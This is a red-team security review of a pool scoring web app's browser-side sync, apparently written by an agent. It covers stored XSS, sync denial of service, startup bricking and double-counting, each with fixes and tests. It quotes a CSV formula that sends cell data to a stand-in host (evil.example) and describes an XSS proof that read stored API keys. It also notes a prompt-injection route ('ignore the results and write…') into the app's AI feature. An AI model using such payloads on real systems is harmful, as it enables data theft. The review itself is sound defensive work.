# Security review: the online database, client side - red team, 2026-12-06

The owner asked: *"send an agent to test db security for hacker, including modern hacking techniques,
fix vulnerabilities"*. The first pass covered the backend ([docs/security-review-2026-12-06-spaces.md](security-review-2026-12-06-spaces.md)).
This second pass covers what runs in the browser: the sync engine (`js/cloud-sync.js` and its hooks in
`js/app.js`), the ☁️ panel, `/manage`, `/admin`, the account pages, and **every screen that shows data
another device wrote**. Every attack ran locally: the real Node accounts backend on ports 5020-5039, headless
Chrome. Nothing was sent to poolmastercounter.com; ports 4173/4174 were never touched.

The app was written when all data was local, so text in it used to be the device owner's own. In a shared
session, whatever one manager writes reaches every member's browser - and a backup file restored from
someone else does the same today, without online mode.

## In short, for the owner

**What affects the live site now** (sign-up and sign-in pages, the app at /play without online mode):

1. **A backup file from someone else could run code in your browser** (finding 1, high). The app's
   🎨 Colorful Report opens as a page of poolmastercounter.com itself, and four of its numbers (the medal,
   the rating, the wins and losses, the bar's width) and the day's date went into it without escaping. A
   hostile backup file - from a shared Drive folder, a link, "Share the last session" - restored with
   *Add to what's here* brings in a report archive like that; opening that day in 🗂️ Past reports ran the
   attacker's script. Shown on the old code: the script read the device's **Anthropic API key and
   Challonge token** from storage and **called the accounts API as the signed-in person** (it listed their
   sessions). Fixed in this branch; live once deployed. Until then: restore backups only from people you trust.
2. **A spreadsheet formula in a name** (finding 5, low): a player called `=HYPERLINK(...)` became a live
   formula in the day report's CSV. Same channel (a backup file). Fixed.
3. **The scoreboard can't be framed by another site any more** (hardening): `/play` and `/camera` now send
   `frame-ancestors 'self'` (the account pages, `/manage` and `/admin` already refused all framing).
4. **Sign-up and sign-in pages**: nothing new found. The `?next=` handling held against every trick tried
   (other sites, `//`, `/\`, `/.//`, control characters, the API, the account forms), and their headers are right.

**Before the shared sessions go live** (the online mode isn't usable yet - the backend isn't deployed):
findings 2, 3 and 4 are fixed here - a hostile manager could stop every member's sync with one document,
make the app unable to open on members' devices (surviving reloads, with no way out), and a lost network
answer counted race wins twice. Decisions that need you are at the end, the **privacy question first**.

| # | Severity | What | Live now? | Status |
|---|---|---|---|---|
| 1 | High | Stored XSS in the 🎨 Colorful Report (today's and 🗂️ Past reports), at the site's own origin: device secrets read, the accounts API used as the victim | **Yes** (a restored backup file) - and in online mode, any manager | Fixed |
| 2 | Medium | One broken part manifest stops every member's sync for good, and stops devices joining | No (online mode) | Fixed |
| 3 | Medium | Data that passes the checks but stops the app's start: a brick that survives reloads, sync dead, no way out | Partly (a restored backup can do it too) | Fixed (stricter checks + 🛟 a way out) |
| 4 | Medium | A write that lands but whose answer is lost, then another change: race wins and games played counted twice | No (online mode) | Fixed |
| 5 | Low | CSV formula injection from names | **Yes** (a restored backup file) | Fixed |
| - | Hardening | /play and /camera framable by other sites | Yes | Fixed (`frame-ancestors 'self'`) |
| - | Hardening | Lookups keyed by server document names on plain objects | No | Fixed (null-prototype maps) |
| - | Info | What a player of a session can read (privacy) | No | **Your decision** - see "For the owner to decide" |

## Scope and method

- **Read in full**: `js/cloud-sync.js`, the ☁️ section of `js/app.js` (`cloudSyncedLsKeys`, `cloudValidate`,
  the merge options, the reloaders, the panel), `js/spaces-client.js`, `manage.html`, `admin.html`,
  `js/account-client.js`, `sw.js`, `js/analytics.js`, the `_headers` writer in `tests/publicbuild/build-public.js`,
  against `docs/sessions-api.md` (its "Security notes": every name is untrusted) and the backend review.
- **Every HTML sink, by hand**: `innerHTML`, `outerHTML`, `insertAdjacentHTML`, `document.write`, `srcdoc`,
  `new Function`/`eval`, string timers, `data-i18n-html`, `href`/`src`/`style` set from data, `window.open`,
  blob pages, across `js/*.js`, `js/lib/*.js`, `index.html`, `camera.html`, `record.html`, `cues.html`,
  `overlay.html`, `follow.html`. Of app.js's 159 `innerHTML` mentions, 151 are `= ""`; the rest are a
  comment, fixed SVG icons, a copy of a `<select>`'s own options, the static rules files and the language
  files' own words. The one HTML page built from data is the Colorful Report, opened as a blob (finding 1).
- **A hostile manager, through the real API** (`tests/probe_cloud_security.js`): a session filled with
  hostile text in every field the app shows - player, team, roster and league names, game history (summary,
  labels, scores), day notes, contacts (also `javascript:` "emails" and phones), ratings (a rating as text),
  tournament results, player logs, the report archive (its numbers and its date too), name translations, the
  graveyard - a payload that closes any context (element, quoted or unquoted attribute, `<style>`, `<title>`,
  `<script>` string) and survives the app's capitalising of names, marking the tab and the origin's storage
  when it runs. A player's device (with device secrets and a theme) switches to it and walks 26 screens, a
  player's page, the night in 3D (map and braid, with the hover cards), the Colorful Report (today's and an
  archived day, each in its own tab), checking for the marker and for any element with an event handler.
  Plus documents named like device settings, the sync record, the big store's generation and the navigation
  history, and `__proto__` / `constructor.prototype` at depth.
- **Fuzzing the app's start**: 78 hostile-but-valid shapes across the synced keys (each passing the first
  version's `cloudValidate`), each loaded at start and at the page it feeds (`#league`, `#tournament`).
- **The sync engine**: broken part manifests (missing parts, a generation nobody wrote, 99,999 parts, a bad
  length), a write that lands with its answer dropped (forwarded from Node, then aborted to the browser),
  a player's writes, analytics with a GA ID switched on, the service worker, postMessage listeners.
- **Fixes**: each confirmed finding has a minimal client fix and a check in `tests/probe_cloud_security.js`
  that **fails on the code before the fix** (the same probe against a copy of the old site, `PMC_SITE=`:
  18 checks fail) and passes after (42 checks, all passing). Then every probe listed under "Tests".

## Findings

### 1. High (live) - stored XSS in the 🎨 Colorful Report

**Where**: `buildDayReportColorfulHtmlFromData()` and `buildColorfulReportShareScript()` in `js/app.js`;
`hydrateArchivedReportImageData()` (🗂️ Past reports › View); `openDayReportColorfulFromData()` opens the
HTML as a `blob:` page - **a page of the site's own origin**, sharing its localStorage and its cookies.

**What**: names were escaped, but `p.medal`, `p.rating`, `p.wins`, `p.losses` went into the HTML as they
were, `p.deltaClass` into a `class` attribute, `p.barPct` into a `style` attribute, and the archived day's
date into the page's script as `JSON.stringify(filename)` (not `<`-escaped: `</script>` closed it). The
report archive is synced (`idb:pmc-big:reportArchive`, checked only to be a list of objects) and comes in
with a restored backup; ratings are synced too (`poolMasterCounter.ratings.v1`), so even **today's** report
ran a rating written as text.

**Repro** (`PHASES=xss` on the old code): Mal (a manager) writes the hostile documents; Vic (a player) opens
🎨 Colorful Report → the marker `rating` set in the origin's storage; 🗂️ Past reports › View → `datestr`
(7 elements with handlers). `PHASES=impact` on the old code: the script read
`sk-ant-VICTIM-0001`, `{"access_token":"chtoken-VICTIM-0003"}` and fetched `/api/account/spaces` as Vic.
`PHASES=backup` on the old code: the same through 💾 Restore › Add to what's here, no online mode.

**Fix**: every value escaped (`escapeHtmlForReport`), the bar's width and the skunk count as clamped numbers
(`reportNumber`), the delta's class one of up/down/flat, the theme's CSS values stripped of `<>{};\`, the file
name `<`-escaped in the script, and the page carries a **Content-Security-Policy with a fresh nonce**
(`default-src 'none'; script-src 'nonce-…'; style-src 'unsafe-inline'; img-src data: blob:`) - only the
report's own share script runs, whatever gets into the data. An archived day is reshaped to what the report
draws (text as text, numbers as numbers, lists as lists) before use.

**Tests**: `tests/probe_cloud_security.js` - "📊 today's colourful report … nothing ran", "the report's page
allows only its own script (a Content-Security-Policy with a nonce)", "🗂️ Past reports › View … nothing
ran", "its 📤 Share button is still there", and the `backup` phase. `probe_report_archive` (its 📤 Share
still makes the PNG under the CSP) and `probe_day_report_share` pass.

### 2. Medium - one broken part manifest stops every member's sync

**Where**: `applyDocs()`, `downloadAll()`, `resolvePushConflicts()` in `js/cloud-sync.js`.

**What**: a value over 1.4 MB is a manifest (`{ $pmcParts: { gen, count, length } }`) plus parts. A part
missing was taken as "a writer is replacing it right now - read again at the next pull", and the pull
threw: **the cursor never moved**. One manifest pointing at parts nobody wrote stopped every member's device
for good - no later change ever arrived, and since a device pushes after it pulls, **managers' devices
stopped sending too**. `use()` (switching a device to the session) failed on it (`parts_missing`), and on a
manifest that can't be right (`bad_parts`), so nobody could join the session either. It lasted until a
manager overwrote that exact key.

**Repro** (`PHASES=dos` on the old code): Mal writes `idb:pmc-big:resetSnapshots` =
`{ $pmcParts: { v: 1, gen: "NoSuchGen1", count: 3, length: 30 } }`, then a day note. Vic's status:
`error / parts_missing`, the note never arrives; a new device's switch fails `parts_missing`; with
`count: 99999` it fails `bad_parts`.

**Fix**: `wholeOrBad()` - parts missing → the manifest is read once more (`docs/get`): a newer version is a
writer replacing it (assembled again); the same version with its parts still missing is broken for good and
**left out**, like any value of the wrong shape. The switch (`downloadAll`) leaves such a value out too
instead of failing.

**Tests**: "a part manifest pointing at parts that don't exist doesn't stop the sync…", "…a device switching
to the session now still can", "…also with a manifest that can't be right", "…its data there".

### 3. Medium - data that stops the app's start, with no way out

**Where**: `cloudValidate()` in `js/app.js` (the shape check at the sync boundary); the start of the app.

**What**: the fuzzing found values that passed the checks but threw during the app's start: a game whose
`winnerIds` is an object (`buildBallControls`), a `null` in a rating's history, a contact that is `null`, a
saved rotation whose `order` is text, a day of a player's log that is `null` or whose `games` is text, a
league without `members` (opening `#league`), and an empty tournament (opening `#tournament`). The start
stops before `cloudStart()`, so **the ☁️ panel is never wired and the sync never starts**: the device can't
even receive the manager's fix, and the data is still there at the next start - a brick, until the person
clears the site's data by hand (and a player has no way to know that). The camera's samples were also only
checked to be a map (a `null` sample entry breaks the camera page).

**Repro** (`PHASES=brick` on the old code): Mal writes each shape; Vic's app doesn't come up again (6 of 6
plus the league page; the page errors as listed above); no way out appears.

**Fix**, two layers:
- `cloudValidate` now refuses those shapes (`cloudListOf`: game `winnerIds`, `tags` and `raceTeams` lists;
  ratings' history entries objects; contacts objects; rotations' `order` a list; rosters' and saved teams'
  players; leagues' `members` a list of objects, `teams`/`matches` lists of objects; player logs' days and
  their games objects; camera samples objects with a list of descriptors). Shapes the app writes all pass.
- **🛟 A way out** (`js/cloud-sync.js` `watchStart` / `rescue`, app.js guards `boot()`): on a device
  working from a session, when the app's start fails - or hasn't come 20 s after the page loaded - the sync
  starts anyway (pulls only; nothing of this device's goes up), so **a manager's fix comes in by itself and
  the page opens again with it**; and a bar says what happened, with **🔄 Try again** (the board, not the
  address's page that may be the broken one) and **📱 Back to this device** (asked first: this device's copy
  of the session's data cleared - the session stays online; changes not sent yet saved to a file first). It
  works even if app.js dies before it hands over its list (the record's synced keys are used). Its words are
  in all five languages (`cloud.rescue*`).

**Tests**: "the app still starts after Mal writes …" (7 shapes); "a page that breaks at start on the
session's data (#tournament, an empty tournament): a way out is offered"; "…Mal puts the data right: the
device takes the fix in by itself and opens normally again"; "…🔄 Try again: the board … still on the
session"; "…📱 Back to this device: asked first, then the session's data cleared …, on this device".

### 4. Medium (integrity) - race wins counted twice after a lost answer

**Where**: the counter rule of `merge3()` and `takeRemote()` in `js/cloud-sync.js`.

**What**: race wins and games played merge by adding both sides' changes (two racks scored on two devices
are two wins). When a device's write **lands but its answer is lost** (bar Wi-Fi) and the device changes
anything else meanwhile, the next pull brings back its own write and merged it as another device's: base 4,
here 5, "there" 5 → 6. The 409 path did the same (the newer push refused because of the device's own earlier
write).

**Repro** (`PHASES=count` on the old code): Mal's device scores Luc (4 → 5); the write is forwarded to the
server from Node and the browser's request aborted; Mal scores Kim. Server: Luc 6, Kim +1, 3 games instead of
2, games played 4 instead of 3.

**Fix**: the record keeps the hashes of values sent and not answered yet (`rec.sent`); a value coming back
that is one of them is this device's own: taken as the synced base, never merged, and what changed here since
goes up on top.

**Test**: "a win whose write landed but whose answer was lost, then another win: each counted once".

### 5. Low (live) - spreadsheet formulas from names in CSV exports

**Where**: `csvField()` in `js/app.js` (the day report, player stats, all players, player lists CSVs).

**What**: a name starting with `=`, `+`, `-` or `@` was written as it is; a spreadsheet takes it as a
formula (`=HYPERLINK("http://evil.example/?"&A1,"Click")` sends a click and cells away; older Excel also ran
DDE). Names come from other managers in a session, or from a restored backup today.

**Fix**: such a cell starts with an apostrophe (text); a plain number stays a number (OWASP's advice).

**Test**: "📄 the day report as CSV: a name starting with = + - @ comes out as text, never a formula".

### Hardening

- **Framing**: `/play`, `/play.html`, `/index.html`, `/camera`, `/camera.html` now send `X-Frame-Options:
  SAMEORIGIN` and `frame-ancestors 'self'` (the scoreboard frames the camera page itself). The risk was low -
  the sign-in cookie is `SameSite=Lax` (not sent inside another site's frame) and browsers partition a framed
  page's storage - but a click-jacked ⚠️ Reset everything or ☁️ Use on this device is no longer possible at
  all. Checked by building the website (`tests/publicbuild/build-public.js … --website`) and reading `_headers`.
- **Null-prototype maps** in `js/cloud-sync.js` for everything keyed by a document's name (`newest`,
  `byId`, the part stash, the server's versions, `uniq`), and the record ignores `__proto__` /
  `constructor` / `prototype` keys: a document named `toString` was silently skipped (never a synced key -
  no impact, but the contract asks for it).

## What held up

- **Every other screen**: the app builds its screens with `createElement` / `textContent`; `T()` results go
  into `textContent`; `data-i18n-html` holds only the language files' own words; confirmations, alerts,
  toasts, the ☁️ panel, session names, the kept-copies list - text only. **The night braid's hover card**
  (`tipHtml`, flagged by the app agent): its `score` comes from `prepare()`, which keeps only numbers - not
  injectable; names there go through `esc()`, colours through a regex or a fixed palette. The camera page
  escapes names (`escapeHtml`, ids through `encodeURIComponent`); the cue viewer escapes every field. 26 screens,
  a player's page and the 3D views drawn with hostile text in every field: nothing ran.
- **`javascript:` and CSS**: no synced value becomes an `href`/`src` (mail and SMS links have a fixed
  `mailto:`/`sms:` prefix); colours set through the CSSOM (no script possible) come from fixed palettes.
- **The allow-list**: documents named like `poolMasterCounter.theme.v1`, `…features.v1`,
  `pmc-camera-settings`, `…bigStoreGen.v1`, `…navHistory.v1` or the sync record itself are never written
  on a member's device (`isSyncedKey`); credential-like names are refused by the server (400) and the
  client. Device secrets were never overwritten nor uploaded (`probe_online_data` checks keys and values).
- **Prototype pollution**: `__proto__` and `constructor.prototype` at depth, in a localStorage value's JSON
  and in a big value: dropped by `clean()`, skipped by the merge; `Object.prototype` untouched.
- **Read-only players**: the device never posted a write; the API answers 403.
- **Replays**: a replayed write carries an old `baseVersion` → 409, nothing applied twice.
- **`/manage`, `/admin`, `js/spaces-client.js`**: text only, names in `<bdi>`, nothing from data in an
  address, a selector or a style; `probe_manage_pages` already throws hostile user, session and player names
  at them. Clickjacking: `frame-ancestors 'none'` on every account page, `/manage` and `/admin` included.
- **Usage tracking**: with a GA ID on, nothing of an invite code, an email, a session's name or id left in
  what it sends (the address is the page's path plus a screen name; typed text is never sent).
- **postMessage**: `camera.html`'s two listeners check `origin` and `source`; `app.js` has no window
  message listener; the BroadcastChannel is same-origin and validated.
- **The service worker** never touches `/api/`; the account pages it keeps are static HTML (no personal data).
- **CSRF**: the backend's Origin check, JSON-only bodies and `SameSite=Lax` (backend review).

## For the owner to decide

1. **Privacy: what a player of a session can read** (measured, `PHASES=privacy`). Every document, in full:
   - **contacts** (`poolMasterCounter.contacts.v1`): every player's email, phone and notes;
   - **camera samples** (`idb:pmc-big:cameraEnrollments`): each player's appearance numbers (clothing
     colours, the OSNet/DINOv2 descriptors), how they stand when they shoot, and when each sample was taken;
   - **Recover Data copies** (`idb:pmc-big:resetSnapshots`): earlier copies of stats, histories and lists -
     including the game logs of players since deleted;
   - and everything else synced: game history, player logs, ratings, day notes, the report archive, rosters,
     teams, tournaments, leagues, name translations, the graveyard.

   Not readable by a player: the members, their emails, the requests, the invitations, the invite code (the
   server leaves them out of a player's view). Options: documents only managers read (a server-side rule per
   key, e.g. contacts and camera samples), or not uploading contacts and camera samples at all. Unchanged here.

   **Decided and done (2026-12-06)**: the owner chose managers-only documents. Keys starting `private:`
   are never sent to a player (left out of changes - values, keys and tombstones - and `missing` from
   `docs/get`, whether they exist or not; docs/sessions-api.md "Keys"). The app keeps contacts, camera
   samples and the Recover Data copies there; a session made before is moved by a manager's device, and a
   player's device drops the copies it had.
2. **A rogue manager can erase or rewrite everything**, and every device follows (by design: managers write).
   A device keeps only its own unsent additions; there is no history on the server. A server-side history
   (the last versions of each document for 30 days, restorable by the owner) - or a copy kept on each device
   before a mass removal - would make that recoverable. Today, backups are the only safety net.
3. **Signing out leaves the session's data on the device** (contacts included) and the device still "online"
   (the sync record keeps the email and the session's name; the status says signed out). On a shared tablet,
   a "Sign out and remove this session's data from this device" choice would help.
4. **Challonge push records are synced** (`…challongeDayPushes.v1`, `…challongeRacePushes.v1`): a manager can
   point another manager's next "push to Challonge" at a different tournament that the victim's own token can
   change (ids are URL-encoded - no path tricks). Low; consider keeping them on the device.
   **Done (2026-12-06)**: they stay on each device (not synced); a manager's device deletes them from a
   session made before.
5. **Deep shapes**: tournaments are checked only to be objects (and leagues' insides partly); a malformed
   one breaks its own page. That is no longer a brick (🛟, Try again opens the board), but a full schema
   check would be a larger job.
6. **A CSP for the app's own pages** would be the strongest guard against a future render bug; the app uses
   inline scripts and many features, so that is a project of its own. The report page has one now.
7. **🤖 AI take reads the session's words**: names and notes written by another manager go into the prompt
   sent with this device's own Anthropic key ("ignore the results and write…" is possible). The answer is
   shown and shared as plain text only, and only the key's owner can ask for one (each ask capped at 16,000
   tokens), so the worst is a silly or rude take in the group chat. Worth knowing; nothing changed.
8. **Google Analytics' "enhanced measurement"**: if "page changes based on browser history events" is on in
   the GA stream, gtag may send its own page views with the full address, including the part after `#`
   (screen names and player codes - not names). Worth switching off in the GA admin.

## Tests

- `tests/probe_cloud_security.js` (new): 42 checks, all passing (~6 min). On the code before the fix 18
  fail - xss 3, backup 1, dos 3, brick 9 (the 7 shapes, the way out, the fix coming in by itself; the phase
  stops there), count 1, csv 1. `PHASES=impact` shows what the XSS was worth (opt-in); `PHASES=privacy`
  prints what a player reads.
- Existing, all passing: `probe_online_data` (55), `probe_manage_pages` (107), `probe_account_pages`,
  `probe_accounts_e2e`, `probe_back_button`, `probe_offline`, `probe_app_update`, `probe_report_archive`,
  `probe_export_all`, `probe_day_report_share`, `test_strings`, `npm test` (181 unit tests, 18 Node checks);
  `probe_features` passes but for "⚙️ Quick settings as before", which fails at the base too.

## Changed files

`js/app.js` (the report builders, `hydrateArchivedReportImageData`, `csvField`, `cloudValidate`, the
`boot()` guard, `cloudInit`'s `rescueWords`), `js/cloud-sync.js` (`wholeOrBad`, `rec.sent`, the 🛟 way out,
null-prototype maps), `languages/*.json` (seven `cloud.rescue*` words in all five languages),
`tests/publicbuild/build-public.js` (framing headers for the scoreboard and camera page),
`tests/probe_cloud_security.js` (new), `tests/README.md`, `docs/sessions-api.md` (a pointer here), this
report. Nothing in `accounts/` changed: every finding was on the client. No `?v=` tags bumped.
